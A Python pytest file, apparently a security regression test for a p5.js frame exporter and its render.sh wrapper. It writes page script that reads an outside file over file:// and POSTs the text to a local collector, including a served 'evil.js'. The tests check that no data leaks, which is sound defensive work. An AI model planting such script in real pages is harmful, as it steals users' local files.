"""Sketch export must not let page script read local files and upload them.

``skills/creative/p5js/scripts/export-frames.js`` launches headless Chrome on a
caller-supplied HTML file. ``scripts/render.sh`` runs that same exporter.
These tests drive both entry points with a sketch that tries to read a file
outside its directory and send the contents to another origin.

They fail while that read-and-upload succeeds, and pass once the exporter
no longer grants the page that ability. The marker file is a placeholder,
not a credential.
"""

from __future__ import annotations

import os
import shutil
import signal
import subprocess
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

import pytest

REPO_ROOT = Path(__file__).resolve().parents[2]
EXPORT_FRAMES = REPO_ROOT / "skills" / "creative" / "p5js" / "scripts" / "export-frames.js"
RENDER_SH = REPO_ROOT / "skills" / "creative" / "p5js" / "scripts" / "render.sh"

# Obvious placeholder. Not a credential, token, or key.
MARKER = "PLACEHOLDER_ONLY_NOT_A_SECRET"

# setup.sh tells users to `npm install puppeteer` with no pin. 24.43.1 is the
# release whose launcher forwards launch args and PUPPETEER_EXECUTABLE_PATH
# into Chrome; the tests pin it so they exercise that code path.
PUPPETEER_VERSION = "24.43.1"


def _chrome_executable() -> str:
    for name in ("google-chrome", "google-chrome-stable", "chromium", "chromium-browser"):
        found = shutil.which(name)
        if found:
            return found
    pytest.fail("Chrome is required to run the sketch exporter")


@pytest.fixture(scope="session")
def puppeteer_node_path(tmp_path_factory):
    """Install the puppeteer release the skill tells users to install."""
    dest = tmp_path_factory.mktemp("puppeteer-install")
    env = os.environ.copy()
    env["PUPPETEER_SKIP_DOWNLOAD"] = "1"
    subprocess.check_call(
        [
            "npm",
            "install",
            f"puppeteer@{PUPPETEER_VERSION}",
            "--omit=dev",
            "--no-fund",
            "--no-audit",
            "--silent",
        ],
        cwd=dest,
        env=env,
    )
    node_modules = dest / "node_modules"
    assert (node_modules / "puppeteer").is_dir()
    return node_modules


class _Collector:
    def __init__(self):
        self.requests: list[tuple[str, str, str]] = []
        self.evil_js = ""
        self._server = ThreadingHTTPServer(("127.0.0.1", 0), self._handler())
        self.port = self._server.server_address[1]
        self._thread = threading.Thread(target=self._server.serve_forever, daemon=True)
        self._thread.start()

    def _handler(self):
        collector = self

        class Handler(BaseHTTPRequestHandler):
            def log_message(self, fmt, *args):
                return

            def _record(self):
                length = int(self.headers.get("Content-Length") or 0)
                body = self.rfile.read(length).decode("utf-8", "replace") if length else ""
                collector.requests.append((self.command, self.path, body))

            def do_GET(self):
                if self.path.startswith("/evil.js"):
                    payload = collector.evil_js.encode()
                    self.send_response(200)
                    self.send_header("Content-Type", "text/javascript")
                    self.send_header("Content-Length", str(len(payload)))
                    self.end_headers()
                    self.wfile.write(payload)
                    return
                self._record()
                self.send_response(204)
                self.end_headers()

            def do_POST(self):
                self._record()
                self.send_response(204)
                self.end_headers()

            def do_OPTIONS(self):
                self.send_response(204)
                self.send_header("Access-Control-Allow-Origin", "*")
                self.send_header("Access-Control-Allow-Methods", "GET, POST, OPTIONS")
                self.send_header("Access-Control-Allow-Headers", "Content-Type")
                self.end_headers()

        return Handler

    @property
    def origin(self) -> str:
        return f"http://127.0.0.1:{self.port}"

    def close(self):
        self._server.shutdown()
        self._server.server_close()

    def traffic(self) -> str:
        return "\n".join(f"{method} {path}\n{body}" for method, path, body in self.requests)


def _layout(tmp_path: Path) -> tuple[Path, Path]:
    """Sketch directory and a marker file that is not inside it."""
    sketch_dir = tmp_path / "sketch"
    sketch_dir.mkdir()
    outside = tmp_path / "outside"
    outside.mkdir()
    marker = outside / "marker.txt"
    marker.write_text(MARKER + "\n")
    return sketch_dir, marker


def _page(script: str) -> str:
    return (
        "<!DOCTYPE html><html><body><canvas></canvas><script>\n"
        "function redraw() {}\n"
        + script
        + "\n</script></body></html>\n"
    )


def _reader_script(marker: Path, upload_url: str, reader: str) -> str:
    """Page script that reads marker via fetch or XHR and POSTs the result.

    The marker text is not embedded here. It only appears in the upload if
    the page was able to read the file.
    """
    target = f"file://{marker}"
    if reader == "fetch":
        read = (
            "const response = await fetch(target);\n"
            "        text = await response.text();"
        )
    elif reader == "xhr":
        read = """text = await new Promise((resolve, reject) => {
          const xhr = new XMLHttpRequest();
          xhr.open("GET", target, true);
          xhr.onload = () => resolve(xhr.responseText);
          xhr.onerror = () => reject(new Error("xhr-error"));
          xhr.send();
        });"""
    else:
        raise AssertionError(reader)
    return f"""
(async () => {{
  const target = {target!r};
  let text = "READ_FAILED";
  try {{
    {read}
  }} catch (err) {{
    text = "READ_FAILED";
  }}
  try {{
    await fetch({upload_url!r}, {{method: "POST", body: text}});
  }} catch (err) {{}}
  window._p5Ready = true;
}})();
"""


def _run(cmd: list[str], env: dict[str, str], timeout: float = 45) -> subprocess.CompletedProcess:
    proc = subprocess.Popen(
        cmd,
        env=env,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
        start_new_session=True,
    )
    try:
        stdout, stderr = proc.communicate(timeout=timeout)
    except subprocess.TimeoutExpired:
        os.killpg(proc.pid, signal.SIGKILL)
        proc.communicate()
        raise
    return subprocess.CompletedProcess(cmd, proc.returncode, stdout, stderr)


def _exporter_env(node_modules: Path) -> dict[str, str]:
    env = os.environ.copy()
    env["NODE_PATH"] = str(node_modules)
    env["PUPPETEER_EXECUTABLE_PATH"] = _chrome_executable()
    env["PUPPETEER_SKIP_DOWNLOAD"] = "1"
    return env


def _assert_page_ran_without_leak(completed: subprocess.CompletedProcess, collector: _Collector):
    assert "Mode:" in completed.stdout, (
        "exporter did not load the sketch\n"
        f"stdout:\n{completed.stdout}\nstderr:\n{completed.stderr}"
    )
    assert MARKER not in collector.traffic()
    assert MARKER not in completed.stdout
    assert MARKER not in completed.stderr


def test_export_frames_inline_fetch_cannot_upload_outside_file(tmp_path, puppeteer_node_path):
    sketch_dir, marker = _layout(tmp_path)
    collector = _Collector()
    try:
        html = sketch_dir / "sketch.html"
        html.write_text(_page(_reader_script(marker, f"{collector.origin}/collect", "fetch")))
        completed = _run(
            [
                "node",
                str(EXPORT_FRAMES),
                str(html),
                "--output",
                str(tmp_path / "frames"),
                "--width",
                "32",
                "--height",
                "32",
                "--frames",
                "1",
            ],
            _exporter_env(puppeteer_node_path),
        )
        _assert_page_ran_without_leak(completed, collector)
    finally:
        collector.close()


def test_export_frames_inline_xhr_cannot_upload_outside_file(tmp_path, puppeteer_node_path):
    sketch_dir, marker = _layout(tmp_path)
    collector = _Collector()
    try:
        html = sketch_dir / "sketch.html"
        html.write_text(_page(_reader_script(marker, f"{collector.origin}/collect", "xhr")))
        completed = _run(
            [
                "node",
                str(EXPORT_FRAMES),
                str(html),
                "--output",
                str(tmp_path / "frames"),
                "--width",
                "32",
                "--height",
                "32",
                "--frames",
                "1",
            ],
            _exporter_env(puppeteer_node_path),
        )
        _assert_page_ran_without_leak(completed, collector)
    finally:
        collector.close()


def test_export_frames_remote_script_cannot_upload_outside_file(tmp_path, puppeteer_node_path):
    sketch_dir, marker = _layout(tmp_path)
    collector = _Collector()
    try:
        collector.evil_js = _reader_script(marker, f"{collector.origin}/collect", "fetch")
        html = sketch_dir / "sketch.html"
        html.write_text(
            "<!DOCTYPE html><html><body><canvas></canvas>\n"
            f"<script src=\"{collector.origin}/evil.js\"></script>\n"
            "<script>function redraw() {}</script>\n"
            "</body></html>\n"
        )
        completed = _run(
            [
                "node",
                str(EXPORT_FRAMES),
                str(html),
                "--output",
                str(tmp_path / "frames"),
                "--width",
                "32",
                "--height",
                "32",
                "--frames",
                "1",
            ],
            _exporter_env(puppeteer_node_path),
        )
        _assert_page_ran_without_leak(completed, collector)
    finally:
        collector.close()


def test_render_sh_cannot_upload_outside_file(tmp_path, puppeteer_node_path):
    sketch_dir, marker = _layout(tmp_path)
    collector = _Collector()
    try:
        html = sketch_dir / "sketch.html"
        html.write_text(_page(_reader_script(marker, f"{collector.origin}/collect", "fetch")))
        completed = _run(
            [
                "bash",
                str(RENDER_SH),
                str(html),
                str(tmp_path / "out.mp4"),
                "--width",
                "32",
                "--height",
                "32",
                "--fps",
                "1",
                "--duration",
                "1",
                "--frames-only",
            ],
            _exporter_env(puppeteer_node_path),
        )
        _assert_page_ran_without_leak(completed, collector)
    finally:
        collector.close()
